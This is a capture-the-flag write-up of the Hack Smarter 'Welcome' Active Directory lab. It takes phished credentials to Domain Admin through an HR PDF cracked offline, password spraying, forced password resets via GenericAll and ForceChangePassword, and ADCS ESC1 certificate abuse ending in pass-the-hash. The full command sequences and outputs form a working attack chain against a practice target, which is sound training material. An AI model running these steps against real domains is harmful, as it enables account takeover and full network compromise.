
# Welcome — Active Directory CTF Writeup
*[[Cybersecurity Knowledge Base 🛡️|🏠 Home]] → [[17-Labs-and-CTF-Writeups 🧪 → [[HackSmarter 🎓]] → Welcome
![welcome-1](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-1.png)

> [!INFO] 🎯 Target Profile
>
> | Field | Value |
> | --- | --- |
> | **Platform** | Hack Smarter — Challenge Lab |
> | **OS** | Windows Server 2022 — Build 20348 |
> | **Hostname** | `DC01` |
> | **Domain** | `WELCOME.local` (AD-integrated, CA is `WELCOME-CA`) |
> | **Target IP** | `10.1.0.231` |
> | **Difficulty** | Easy |
> | **Starting Creds** | `e.hills:Il0vemyj0b2025!` (recovered from a simulated phishing engagement) |
> | **Outcome** | `e.hills` → cracked HR share PDF for the org's temp password → sprayed it → `a.harris` (WinRM) → `GenericAll` on `i.park` → `ForceChangePassword` on `svc_ca` → ADCS **ESC1** → Domain Admin (`Administrator`) |

## 📑 Contents

- [[#Objective]]
- [[#1. Initial Reconnaissance]]
- [[#2. Protocol Sweep & Hosts File]]
- [[#3. User Enumeration]]
- [[#4. Initial BloodHound Pass]]
- [[#5. SMB Share Enumeration]]
- [[#6. HR PDF Extraction and Offline Cracking]]
- [[#7. Password Spraying — a.harris]]
- [[#8. WinRM Access & user.txt]]
- [[#9. BloodHound — a.harris → i.park]]
- [[#10. GenericAll Abuse — Password Reset on i.park]]
- [[#11. BloodHound — i.park → svc_ca / svc_web]]
- [[#12. ForceChangePassword Abuse — svc_ca]]
- [[#13. ADCS Discovery — ESC1 on Welcome-Template]]
- [[#14. ESC1 Exploitation — Domain Admin Certificate]]
- [[#15. Domain Admin Shell & root.txt]]
- [[#Attack Chain Summary]]
- [[#Lessons Learned]]
- [[#References]]

---

## Objective

> [!INFO] 🧭 The Box
> You are a member of the Hack Smarter Red Team. During a phishing engagement you recovered credentials for the client's Active Directory environment. Use them to enumerate the environment, elevate privileges, and demonstrate impact — a realistic **assumed-breach** scenario rather than a technical initial-access exercise.

```text
e.hills:Il0vemyj0b2025!
```

---

## 1. Initial Reconnaissance

```bash
rustscan -a 10.1.0.231 --ulimit 5000 -- -sC -sV -oN nmap-tcp.txt
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap          Active Directory LDAP (Domain: WELCOME.local)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http
636/tcp   open  ssl/ldap
3268/tcp  open  ldap          Global Catalog
3269/tcp  open  ssl/ldap
3389/tcp  open  ms-wbt-server
5357/tcp  open  http          Microsoft HTTPAPI httpd 2.0
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (WinRM)
9389/tcp  open  mc-nmf        .NET Message Framing

| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Issuer: commonName=WELCOME-CA/domainComponent=WELCOME
| rdp-ntlm-info:
|   Target_Name: WELCOME
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: WELCOME.local
|   Product_Version: 10.0.20348
```

`53/88/389/636/3268` confirm a full **Domain Controller** — the same shape as [[Arasaka 🗡️|Arasaka]]. The cert issuer `WELCOME-CA` is the ADCS hint again, and it becomes the final privesc path ([[#13. ADCS Discovery — ESC1 on Welcome-Template|Section 13]]). Unlike Arasaka's assumed-breach entry point, this engagement starts from **phished credentials**, so the first move is validating what `e.hills` can actually reach, not scanning for a foothold.

---

## 2. Protocol Sweep & Hosts File

```bash
nxs 10.1.0.231 -u e.hills -p 'Il0vemyj0b2025!'
```

![welcome-2](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-2.png)

| Protocol | Result | Notes |
| --- | --- | --- |
| WMI | auth ok, no output | — |
| **LDAP** | **READ** | all **11 domain users** enumerated in one pass |
| SMB | READ | `NETLOGON` / `SYSVOL` readable |
| RDP | auth ok | not pursued |
| WinRM | ❌ rejected | `e.hills` not in Remote Management Users |

Generate and apply the hosts file while here:

```bash
nxc smb 10.1.0.231 -u e.hills -p 'Il0vemyj0b2025!' --generate-hosts-file host
cat host | sudo tee -a /etc/hosts
```

![welcome-3](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-3.png)

`LDAP` readable is the important line — it means BloodHound collection later needs no extra privileges, and account descriptions are up for grabs right now.

---

## 3. User Enumeration

```bash
nxc smb 10.1.0.231 -u e.hills -p 'Il0vemyj0b2025!' --users-export users
```

![welcome-4](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-4.png)

```text
Administrator   Built-in account for administering the computer/domain
Guest           Built-in account for guest access to the computer/domain
krbtgt          Key Distribution Center Service Account
e.hills
j.crickets
e.blanch
i.park          IT Intern
j.johnson
a.harris
svc_ca
svc_web         Web Server in Progress
```

Two descriptions stand out immediately: `i.park` — **IT Intern** (a classically over-permissioned junior account) and `svc_web` — **Web Server in Progress** (an unfinished service account). Both end up mattering later, but `svc_ca`'s _name_ alone is the real ADCS tell.

---

## 4. Initial BloodHound Pass

```bash
rusthound-ce -d WELCOME.local -u e.hills -p 'Il0vemyj0b2025!' -n 10.1.0.231 -o ./bloodhound
```

![welcome-5](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-5.png)

Ingest into BloodHound CE and mark `e.hills` as owned — no edges out of this account lead anywhere useful. `e.hills` is a dead end on its own; the way forward has to come from file shares, not graph edges yet.

---

## 5. SMB Share Enumeration

```bash
nxc smb 10.1.0.231 -u e.hills -p 'Il0vemyj0b2025!' --shares
```

![welcome-6](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-6.png)

| Share | Permissions | Remark |
| --- | --- | --- |
| ADMIN$ | — | Remote Admin |
| C$ | — | Default share |
| **Human Resources** | READ | custom share |
| IPC$ | READ | Remote IPC |
| NETLOGON | READ | Logon server share |
| SYSVOL | READ | Logon server share |

A custom **Human Resources** share, readable by a standard user, is worth spidering immediately.

---

## 6. HR PDF Extraction and Offline Cracking

```bash
nxc smb 10.1.0.231 -u e.hills -p 'Il0vemyj0b2025!' -M spider_plus -o DOWNLOAD=TRUE OUTPUT_FOLDER=.
```

![welcome-7](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-7.png)

One readable file worth opening: **`Welcome Start Guide.pdf`** — password-protected. Crack it offline:

```bash
pdf2john Welcome\ Start\ Guide.pdf > pdf.hash
john --wordlist=/usr/share/wordlists/rockyou.txt pdf.hash
```

![welcome-8](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-8.png)

```text
humanresources   (pdf.hash)
```

Open the now-decrypted PDF:

![welcome-9](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-9.png)

It's an HR onboarding guide, and it states the org's **temporary/default password outright**: `Welcome2025!@`. A single PDF, same pattern as [[New-Hire 🏆|New Hire]]'s `employees.eml` — the file wasn't an exploit, it was a policy document that leaked a credential by just existing on a readable share.

> [!SUCCESS] 🔑 Credential Recovered
> Org-wide temp password: `Welcome2025!@` — from the HR onboarding PDF, password itself recovered via `pdf2john` + rockyou.

---

## 7. Password Spraying — a.harris

Spray the temp password across the full user list:

```bash
nxs 10.1.0.231 -u users -p 'Welcome2025!@'
```

![welcome-10](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-10.png)

```text
[+] a.harris:Welcome2025!@  VALID  SMB: login verified
```

One hit out of 11 — `a.harris` never rotated the temp password, and `nxs` confirms it also grants **WinRM EXEC** (`whoami: welcome\a.harris`), unlike every other account seen so far.

> [!SUCCESS] 🔑 Round 2 Credentials
> `a.harris : Welcome2025!@` — temp password never changed, grants WinRM.

---

## 8. WinRM Access & user.txt

```bash
evil-winrm -i 10.1.0.231 -u 'a.harris' -p 'Welcome2025!@'
```

![welcome-11](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-11.png)

```powershell
*Evil-WinRM* PS C:\Users\a.harris\Documents> type "C:/Users/a.harris/Desktop/user.txt"
```

Shell and `user.txt` both land from a password that was only ever meant to last one login.

---

## 9. BloodHound — a.harris → i.park

Re-run BloodHound analysis now that there's a real foothold:

![welcome-12](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-12.png)

`a.harris` is a member of the **HR** group, which holds **`GenericAll`** on `i.park` — full control, including a forced password reset.

---

## 10. GenericAll Abuse — Password Reset on i.park

From the existing WinRM session as `a.harris`:

```powershell
*Evil-WinRM* PS C:\Users\a.harris\Documents> net user i.park password@123 /domain
```

```text
The command completed successfully.
```

Verify the new credential:

```bash
nxs 10.1.0.231 -u 'i.park' -p 'password@123'
```

![welcome-13](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-13.png)

> [!SUCCESS] 🔑 Round 3 Credentials
> `i.park : password@123` — forced via the HR group's `GenericAll`.

---

## 11. BloodHound — i.park → svc_ca / svc_web

Zooming out on `i.park`'s BloodHound context shows the **Helpdesk** group chain reaching toward `svc_ca`, which already carries an **ADCSESC1** edge against the `WELCOME.LOCAL` domain itself:

![welcome-14](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-14.png)

Zooming into the specific edges, `i.park` is a member of **Helpdesk**, which holds **`ForceChangePassword`** on both `svc_web` and `svc_ca`:

![welcome-15](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-15.png)

`svc_ca` is the clear target — the name, the earlier ESC1 edge, and the account description from [[#3. User Enumeration|Section 3]] all point at ADCS.

---

## 12. ForceChangePassword Abuse — svc_ca

```bash
bloodyad -H DC01.welcome.local -d welcome.local -u 'i.park' -p 'password@123' set password 'svc_ca' 'password@321'
```

```text
[+] Password changed successfully!
```

```bash
nxs 10.1.0.231 -u 'svc_ca' -p 'password@321'
```

![welcome-16](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-16.png)

> [!SUCCESS] 🔑 Round 4 Credentials
> `svc_ca : password@321` — forced via the Helpdesk group's `ForceChangePassword`.

---

## 13. ADCS Discovery — ESC1 on Welcome-Template

```bash
certipy-ad find -u 'svc_ca@welcome.local' -p 'password@321' -dc-ip 10.1.0.231 -vulnerable -stdout
```

```text
Certificate Templates
  Template Name          : Welcome-Template
  Enabled                : True
  Client Authentication  : True
  Enrollee Supplies Subject : True
  Requires Manager Approval : False
  Enrollment Rights      : WELCOME.LOCAL\svc ca, Domain Admins, Enterprise Admins

  [!] Vulnerabilities
    ESC1  : Enrollee supplies subject and template allows client authentication.
    ESC17 : Enrollee supplies subject and template allows server authentication.
```

`Welcome-Template` grants `svc_ca` enrollment rights, lets the requester supply an arbitrary SAN, and requires no manager approval — textbook **ESC1**. This matches the `ADCSESC1` edge BloodHound already flagged against `svc_ca` in [[#11. BloodHound — i.park → svc_ca / svc_web|Section 11]].

---

## 14. ESC1 Exploitation — Domain Admin Certificate

```bash
certipy-ad req -u 'svc_ca@welcome.local' -p 'password@321' -dc-ip 10.1.0.231 -target 10.1.0.231 \
  -dc-host WELCOME.LOCAL -ca 'WELCOME-CA' -template 'Welcome-Template' -upn 'administrator@welcome.local'
```

```text
[*] Request ID is 22
[*] Got certificate with UPN 'administrator@welcome.local'
[*] Wrote certificate and private key to 'administrator.pfx'
```

Authenticate with the certificate to pull a TGT + NT hash via PKINIT:

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.0.231
```

![welcome-17](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-17.png)

```text
[*] Got TGT
[*] Got hash for 'administrator@welcome.local': aad3b435b51404eeaad3b435b51404ee:0cf1b799460a39c852068b7c0574677a
```

No key-expiry snag this time — straight to the `Administrator` NT hash.

> [!SUCCESS] 🔑 Final Credential
> `Administrator` NT hash — recovered via ESC1 PKINIT authentication against `Welcome-Template`.

---

## 15. Domain Admin Shell & root.txt

```bash
evil-winrm -i 10.1.0.231 -u 'administrator' --hash 0cf1b799460a39c852068b7c0574677a
```

![welcome-18](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/welcome-18.png)

>Domain Administrator — full compromise, five credential hops after the initial phished password.

---

## Attack Chain Summary

```text
e.hills:Il0vemyj0b2025! (phished creds)
├─ BloodHound (e.hills) → no useful edges, back to file shares
└─ "Human Resources" SMB share → Welcome Start Guide.pdf (password-protected)
   └─ cracked (pdf2john + rockyou) → humanresources
      └─ PDF reveals org temp password: Welcome2025!@
         └─ Spray → only a.harris never rotated it (WinRM)
            └─ BloodHound → HR group → GenericAll → i.park
               └─ net user (forced reset) → i.park:password@123
                  └─ BloodHound → Helpdesk group → ForceChangePassword → svc_ca
                     └─ bloodyAD (forced reset) → svc_ca:password@321
                        └─ Certipy → Welcome-Template vulnerable to ESC1
                           └─ ESC1 as administrator → TGT + NT hash
                              └─ pass-the-hash (evil-winrm) → Domain Admin shell → root.txt
```

---

## Lessons Learned

- **Assumed-breach doesn't mean assumed-access** — `e.hills`'s own BloodHound edges were a dead end; the way in came from a file share, not the graph.
- **Readable HR shares are a recurring AD weak point** — same pattern as [[New-Hire 🏆|New Hire]] and [[Arasaka 🗡️|Arasaka]]: a document on a readable share leaked a password simply by existing.
- **Temp/default passwords in onboarding docs are a standing liability** — if the policy says "must change on first login" but nothing enforces it, spray that password across every account; someone always skipped the step.
- **Account descriptions keep paying off** — `i.park`: "IT Intern" and `svc_ca`'s very name both signaled where the real privilege sat before BloodHound confirmed it.
- **`GenericAll`/`ForceChangePassword` chains compound** — each hop (`a.harris` → `i.park` → `svc_ca`) was a single forced password reset, not an exploit; the privilege escalation was entirely DACL abuse until the very last step.
- **BloodHound's ADCS edges (`ADCSESC1`) are worth spotting before Certipy confirms them** — the graph flagged the path from `svc_ca` to the domain well before the formal `-vulnerable` check.
- **Validate every forced credential with an auth-check tool (`nxs`) before committing to the next abuse step** — confirms the reset landed and shows exactly which protocols it unlocked.
- **ESC1 doesn't always hit a snag** — unlike [[Arasaka 🗡️|Arasaka]], this one authenticated cleanly against `Administrator` on the first attempt; don't assume every box needs a password-expiry workaround.

---
## References

- [RustScan (GitHub)](https://github.com/bee-san/RustScan)
- [NetExec (GitHub)](https://github.com/Pennyw0rth/NetExec)
- [nxs (GitHub)](https://github.com/nicetrykiddo/nxs)
- [RustHound-CE (GitHub)](https://github.com/OPENCYBER-FR/RustHound-CE)
- [BloodHound CE](https://bloodhound.specterops.io/)
- [bloodyAD (GitHub)](https://github.com/CravateRouge/bloodyAD)
- [Certipy Wiki — Privilege Escalation](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [John the Ripper](https://www.openwall.com/john/)

---

**🏷️ Tags:** `lab` `ctf` `windows` `active-directory`

---

